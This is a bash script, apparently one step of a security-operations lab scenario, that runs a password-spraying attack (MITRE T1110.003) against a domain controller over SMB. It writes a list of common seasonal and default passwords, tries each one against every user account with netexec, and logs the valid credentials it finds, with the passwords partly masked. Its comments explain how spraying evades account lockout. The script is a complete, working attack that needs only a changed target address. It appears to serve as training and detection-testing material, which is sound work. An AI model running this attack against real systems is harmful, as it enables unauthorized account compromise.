#!/bin/bash
# Phase 4 step 3 — password spraying against DC01 over SMB (T1110.003)
# Few common passwords x every user, instead of many passwords x one user, to stay under
# lockout thresholds. (This domain has LockoutThreshold = 0: no lockout at all.)
# Run: python scripts/labssh.py kali01 -f scripts/attack-scenarios/03-password-spray.sh
set -u
cd /home/kali
printf '%s\n' 'Winter2026!' 'Autumn2026!' 'Summer2026!' 'Spring2026!' 'Welcome1!' 'Password1!' 'Soclab2026!' 'Company123!' > spray.txt
echo "== start $(date -u +%FT%TZ)  ($(wc -l < users.txt) users x $(wc -l < spray.txt) passwords)"
netexec smb 10.10.10.10 -u users.txt -p spray.txt --continue-on-success </dev/null 2>/dev/null \
  | grep -F '[+]' | sed -E 's/:(..)[^: ]*( *)$/:\1******\2/' | tee spray.found
echo "== valid credentials: $(grep -c '\[+\]' spray.found)"
echo "== end $(date -u +%FT%TZ)"
